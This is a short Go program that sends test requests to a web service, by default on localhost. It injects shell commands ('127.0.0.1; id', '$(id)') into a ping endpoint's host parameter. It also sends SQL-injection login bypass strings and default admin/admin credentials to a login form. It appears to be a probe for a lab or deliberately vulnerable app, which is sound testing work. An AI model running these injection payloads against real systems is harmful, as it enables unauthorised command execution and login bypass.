package main

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

func main() {
	base := os.Getenv("TARGET")
	if base == "" {
		base = "http://127.0.0.1:18080"
	}
	client := &http.Client{Timeout: 10 * time.Second}

	probe := func(name, method, u string, form url.Values) {
		var body io.Reader
		if form != nil {
			body = strings.NewReader(form.Encode())
		}
		req, err := http.NewRequest(method, u, body)
		if err != nil {
			fmt.Printf("[%s] build error: %v\n", name, err)
			return
		}
		if form != nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		resp, err := client.Do(req)
		if err != nil {
			fmt.Printf("[%s] request error: %v\n", name, err)
			return
		}
		defer resp.Body.Close()
		data, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		fmt.Printf("=== %s ===\n", name)
		fmt.Printf("GET/POST %s\n", u)
		if form != nil {
			fmt.Printf("FORM %s\n", form.Encode())
		}
		fmt.Printf("STATUS %s\n", resp.Status)
		fmt.Printf("BODY (%d bytes):\n%s\n\n", len(data), string(data))
	}

	probe("ping-baseline", "GET", base+"/ping?host="+url.QueryEscape("127.0.0.1"), nil)
	probe("ping-semicolon", "GET", base+"/ping?host="+url.QueryEscape("127.0.0.1; id"), nil)
	probe("ping-subshell", "GET", base+"/ping?host="+url.QueryEscape("$(id)"), nil)

	f := url.Values{"username": {"admin"}, "password": {"admin"}}
	probe("login-admin", "POST", base+"/login", f)
	f = url.Values{"username": {"foo"}, "password": {"bar"}}
	probe("login-foo", "POST", base+"/login", f)
	f = url.Values{"username": {"admin' OR '1'='1'--"}, "password": {"anything"}}
	probe("login-or-true", "POST", base+"/login", f)
	f = url.Values{"username": {"admin'--"}, "password": {"anything"}}
	probe("login-comment", "POST", base+"/login", f)
}

